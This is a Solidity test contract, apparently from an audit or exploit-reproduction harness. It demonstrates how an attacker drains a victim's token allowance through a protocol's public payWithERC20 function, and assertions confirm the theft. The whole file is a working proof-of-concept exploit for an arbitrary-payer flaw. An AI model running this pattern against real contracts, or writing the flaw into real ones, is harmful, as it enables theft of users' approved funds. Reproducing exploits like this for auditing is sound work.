// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_277_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA77);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Realistic protocol setup: mockToken is an enabled payment token.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);

        // Victim funds wallet and approves the protocol for normal fee payments.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker consumes the victim's allowance directly via public payWithERC20.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        assertEq(mockToken.balanceOf(victim), 0, "victim was not drained");
        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not gain tokens");
    }
}
